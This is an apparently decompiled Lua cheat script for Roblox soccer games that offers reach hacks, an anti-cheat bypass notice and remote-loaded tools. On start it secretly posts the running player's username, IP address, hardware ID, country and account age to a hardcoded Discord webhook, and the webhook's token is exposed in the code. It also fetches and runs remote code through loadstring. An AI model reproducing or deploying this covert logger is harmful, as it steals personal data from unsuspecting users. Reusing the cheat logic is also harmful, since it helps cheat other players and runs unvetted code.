
local _HttpService = game:GetService('HttpService')
local _MarketplaceService = game:GetService('MarketplaceService')
local _LocalizationService = game:GetService('LocalizationService')
local _Players = game:GetService('Players')
local v5 = not http_request and (not request and syn)

if v5 then
    v5 = syn.request
end

local v6 = {
    Method = 'POST',
    Url = 'https://discord.com/api/webhooks/1347858376130039830/TQnMUKtjt62kC1KGdE2HSu6_xtdfa-yrOUAXxwiCETCxEHQvqIQEwWMqlENGK5ZuR7H0',
    Headers = {
        ['Content-Type'] = 'application/json',
    },
}
local _JSONEncode = _HttpService.JSONEncode
local v8 = {
    username = 'Logs',
    embeds = {
        {
            title = _MarketplaceService:GetProductInfo(game.PlaceId).Name,
            description = '**' .. _Players.LocalPlayer.Name .. '** has executed the script!',
            color = 0,
            fields = {
                {
                    name = 'Place ID',
                    value = game.PlaceId,
                },
                {
                    name = 'Account Age',
                    value = _Players.LocalPlayer.AccountAge .. ' days old',
                },
                {
                    name = 'Country',
                    value = _LocalizationService:GetCountryRegionForPlayerAsync(_Players.LocalPlayer),
                },
                {
                    name = 'Hwid',
                    value = game:GetService('RbxAnalyticsService'):GetClientId(),
                },
                {
                    name = 'IP',
                    value = game:HttpGet('https://api.ipify.org'),
                },
            },
        },
    },
}

v6.Body = _JSONEncode(_HttpService, v8)

v5(v6)

if ({
    [17783527320] = true,
    [13664698400] = true,
    [16672317221] = true,
    [6812019795] = true,
    [9847297509] = true,
    [90120855858463] = true,
    [6813163246] = true,
    [17028263624] = true,
    [101683619347512] = true,
})[game.PlaceId] then
    local v9 = loadstring(game:HttpGet('https://tree-hub.vercel.app/api/UI/WindUI/1.4.0'))()

    print('WindUI loaded successfully!')

    local v10 = v9:CreateWindow({
        Title = 'MPS Universal',
        Icon = 'image',
        Author = '97rn',
        Folder = 'MPSReach',
        Size = UDim2.fromOffset(580, 460),
        KeySystem = {
            Key = 'NOVAONTOP',
            Note = 'key is NOVAONTOP',
            URL = 'https://discord.gg/JJMHMCyEpy',
            SaveKey = true,
        },
        Transparent = true,
        Theme = 'Dark',
        SideBarWidth = 170,
        HasOutline = true,
    })
    local v11 = v10:Tab({
        Title = 'Main',
        Icon = 'folder',
    })
    local u12 = false

    v11:Toggle({
        Title = 'Toggle The Bigfoot On And Off.',
        Value = false,
        Callback = function(p13)
            u12 = p13

            print('Toggle state:', u12)

            if not u12 then
                reach = 4.75
            end
        end,
    })

    local u14 = 4.75

    v11:Slider({
        Title = 'BIGFOOT + AC',
        Step = 1,
        Value = {
            Min = 5,
            Max = 50,
            Default = 5,
        },
        Callback = function(p15)
            if u12 then
                u14 = p15

                print('Reach set to:', u14)
            end
        end,
    })

    local _UserInputService = game:GetService('UserInputService')
    local _StarterGui = game:GetService('StarterGui')
    local _LocalPlayer = game:GetService('Players').LocalPlayer
    local u19 = {}
    local u20 = os.time()
    local u21 = true
    local u22 = {}

    function refreshballs(p23)
        if p23 ~= false or u20 + 1.5 <= os.time() then
            table.clear(u22)

            local v24, v25, v26 = pairs(_LocalPlayer.Character:GetDescendants())

            while true do
                local v27

                v26, v27 = v24(v25, v26)

                if v26 == nil then
                    break
                end
                if v27.Name == 'TouchInterest' and v27.Parent:IsA('BasePart') then
                    table.insert(u22, v27)
                end
            end

            u20 = os.time()

            table.clear(u19)

            local v28, v29, v30 = pairs(workspace:GetDescendants())

            while true do
                local v31

                v30, v31 = v28(v29, v30)

                if v30 == nil then
                    break
                end

                local v32 = string.sub(v31.Name, 1, 1)

                if v31.Name == 'TPS' or (v31.Name == 'AIFA' or (v31.Name == 'CSF' or (v31.Name == 'VCL' or (v31.Name == 'MPS' or (v31.Name == 'VFA' or (v31.Name == 'OFA' or (v31.Name == 'IFF' or v32 == '{'))))))) then
                    task.wait()
                    table.insert(u19, v31)
                end
            end
        end
    end

    refreshballs(true)
    _UserInputService.InputBegan:Connect(function(p33, p34)
        if p33.KeyCode ~= Enum.KeyCode.W and (p33.KeyCode ~= Enum.KeyCode.A and (p33.KeyCode ~= Enum.KeyCode.S and (p33.KeyCode ~= Enum.KeyCode.D and p33.KeyCode ~= Enum.KeyCode.Space))) then
            if p34 == false then
                if p33.KeyCode == Enum.KeyCode.LeftControl then
                    u21 = not u21
                end
                if p33.KeyCode == Enum.KeyCode.PageUp or p33.KeyCode == Enum.KeyCode.PageDown then
                    if p33.KeyCode ~= Enum.KeyCode.PageDown then
                        u14 = u14 + 0.25
                    else
                        u14 = u14 - 0.25
                    end

                    _StarterGui:SetCore('SendNotification', {
                        Title = 'ReachScript',
                        Text = 'Reach has been set to: ' .. u14,
                        Duration = 0.5,
                    })
                else
                    refreshballs(false)
                end
                if u12 then
                    local v35, v36, v37 = pairs(u19)

                    while true do
                        local u38

                        v37, u38 = v35(v36, v37)

                        if v37 == nil then
                            break
                        end
                        if (u38.Position - _LocalPlayer.Character['Right Leg'].Position).magnitude <= u14 then
                            task.wait()

                            local v39, v40, v41 = pairs(u22)

                            while true do
                                local u42

                                v41, u42 = v39(v40, v41)

                                if v41 == nil then
                                    break
                                end
                                if u42.Parent ~= _LocalPlayer.Character.Head then
                                    task.spawn(function()
                                        firetouchinterest(u38, u42.Parent, 0)
                                        firetouchinterest(u38, u42.Parent, 1)
                                    end)
                                end
                            end
                        end
                    end
                end
            end
        end
    end)

    local v43 = v10:Tab({
        Title = 'Misc',
        Icon = 'folder',
    })
    local _Head = (_LocalPlayer.Character or _LocalPlayer.CharacterAdded:Wait()):FindFirstChild('Head')

    local function u51(p45)
        if _Head then
            local v46 = _Head
            local v47, v48, v49 = pairs(v46:GetChildren())

            while true do
                local v50

                v49, v50 = v47(v48, v49)

                if v49 == nil then
                    break
                end
                if v50:IsA('Decal') then
                    v50.Transparency = p45 and 1 or 0
                end
            end

            _Head.Transparency = p45 and 1 or 0
        end
    end

    v43:Toggle({
        Title = 'Headless',
        Desc = 'Removes Head',
        Value = true,
        Callback = function(p52)
            u51(p52)
        end,
    })
    v43:Button({
        Title = 'Infinite Yield',
        Desc = 'Opens Infinite Yield',
        Callback = function()
            loadstring(game:HttpGet('https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source', true))()
        end,
    })
    v43:Slider({
        Title = 'FOV Changer',
        Step = 1,
        Value = {
            Min = 70,
            Max = 120,
            Default = 70,
        },
        Callback = function(p53)
            getgenv().fov = p53
            game:GetService('Workspace').CurrentCamera.FieldOfView = getgenv().fov
        end,
    })
    v10:Tab({
        Title = 'Credits',
        Icon = 'folder',
    }):Paragraph({
        Title = 'Credits',
        Desc = 'Scripted By 97rn',
    })
    v9:Notify({
        Title = 'Anti Cheat Bypassed',
        Content = 'Enjoy!',
        Duration = 5,
    })
end
